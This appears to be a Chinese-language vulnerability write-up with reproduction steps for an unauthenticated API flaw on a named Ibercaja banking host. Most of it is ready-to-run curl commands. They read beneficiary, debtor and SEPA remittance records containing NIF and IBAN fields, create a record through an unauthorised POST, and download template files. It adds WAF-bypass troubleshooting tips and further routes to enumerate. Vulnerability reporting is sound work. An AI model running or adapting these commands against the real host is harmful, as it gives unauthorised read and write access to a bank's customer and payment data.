# Ibercaja ficherospro.ibercaja.es — ibc-gw-all-api「demo-」前缀未授权读写

## 前置条件
- 目标主机公网可达：https://ficherospro.ibercaja.es（IIS / .NET，DataTables 风格 JSON API）
- 无需任何 Cookie / Authorization / Token / NTLM
- 必须显式 `Content-Type: application/json`，且 body 非空；否则被 IIS/WAF 回 403
- 本机若有系统代理，curl 加 `--noproxy '*'`，判据同时校验 Content-Type 与 recordsTotal

## 漏洞形态
同一网关下两组前缀：
| 前缀 | 鉴权 | 实测 |
|---|---|---|
| `/ibc-gw-all-api/api/argus-*`（正式） | 有 | GET 401 / POST 403 |
| `/ibc-gw-all-api/api/demo-argus-*`（演示） | **无** | GET/POST 200/201 出业务数据 |

即鉴权只挂在正式路由上，demo 路由在生产主机裸奔。数据带 companyId 与 "Remesa Demo" 标签，像演示租户，
但字段是真实格式 NIF / IBAN / 收款账号，故可作金融客户数据面 reconnaissance 与「未授权写入」证据。

## 复现步骤

### 0) 变量
```bash
HOST=ficherospro.ibercaja.es
API=https://$HOST/ibc-gw-all-api/api
BODY='{"dataTablesInput":{"draw":1,"columns":[{"data":"name","name":"","searchable":true,"orderable":true,"search":{"value":"","regex":false}}],"order":[{"column":0,"dir":"asc"}],"start":0,"length":10,"search":{"value":"","regex":false}}}'
```

### 1) 受益人列表（未授权读，含 NIF / IBAN / benpagId / companyId）
```bash
curl -sk -i "$API/demo-argus-benpags/find/" -H 'Content-Type: application/json' --data "$BODY"
```
回显特征：`HTTP/1.1 200` + `application/json;charset=UTF-8`，
`{"draw":1,"recordsTotal":N,"data":[{"id":...,"benpagId":...,"cccId":...,"companyId":...,
"name":"Beneficiario ...","nif":"<DNI格式>","mainAccount":"ES16...","mandatoAsociado":...}]}`

### 2) 代收债务方（公司名 + NIF）
```bash
curl -sk -i "$API/demo-argus-debtor-fact/find/" -H 'Content-Type: application/json' --data "$BODY"
```
回显特征：200，`recordsTotal` 有值，`data[].Nombre / .Nif / .FormaPago`（FormaPago=RECIBO）。

### 3) 19SEPA 汇款单 + 未授权写入
```bash
# 读
curl -sk -i "$API/demo-argus-remittances-19sepa/find/" -H 'Content-Type: application/json' --data "$BODY"
# 写：打到集合端点（无 find/）
curl -sk -i -X POST "$API/demo-argus-remittances-19sepa/" -H 'Content-Type: application/json' --data "$BODY"
```
回显特征：读 200/recordsTotal；写 **HTTP 201** 并返回新建对象（id / name / currency / deIdCod 等）。
201 即证明无鉴权写入；只打一次做证据，不要批量写。

### 4) 预设模板匿名下载
```bash
curl -sk -D - -o t.xlsx "$API/demo-preset-templates/download/1"
file t.xlsx   # Microsoft Excel 2007+ / OOXML, 45640 bytes, PK 头
```
回显头：`Content-Type: application/vnd.ms-excel`、
`Content-Disposition: attachment; filename=plantilla*.xlsx`、`Content-Length: 45640`。

### 5) 对照组（必需）
```bash
curl -sk -o /dev/null -w '%{http_code}\n' "$API/argus-product/"                       # 401
curl -sk -o /dev/null -w '%{http_code}\n' -X POST "$API/argus-benpags/find/" \
     -H 'Content-Type: application/json' --data "$BODY"                                # 403
```
对照组证明「网关本身有鉴权，问题只在 demo 前缀」，避免把整体缺失鉴权误报成同一问题。

## 同族其他 demo 路由（可继续枚举）
- `/api/demo-argus-order-19-sepa`（订单）
- `/api/demo-argus-templates`（模板列表）
- `/api/demo-argus-benpag-groups`（受益分组）
- `/api/demo-preset-templates/download/{id}`（模板文件）

## 判据
- 成立：200 + application/json + 非空 recordsTotal/data，且正式前缀同路径 401/403；
- 不成立：403（多半是 Content-Type/body 问题）、401、或返回 HTML（路径错/落 WAF 页）。

## 失败常见原因
1. 空 body 或 `Content-Type: text/plain` → IIS/WAF 403（最常见假阴性）；
2. 漏 `/ibc-gw-all-api/api/` 双层前缀 → 404/401；
3. 走公司代理拿到代理页假 200 —— 必须校验 body 是 JSON 且有 recordsTotal；
4. 用 GET 打集合端点且不带 body → 405/403，不代表路径不存在。

## 定级说明
medium：数据带 Demo 租户标签，实际可利用性限于演示数据面；但暴露了真实格式的 NIF/IBAN/公司 NIF、
内部 ID 体系（companyId/benpagId/cccId）以及「未授权写入」能力，且是生产主机的鉴权设计缺陷。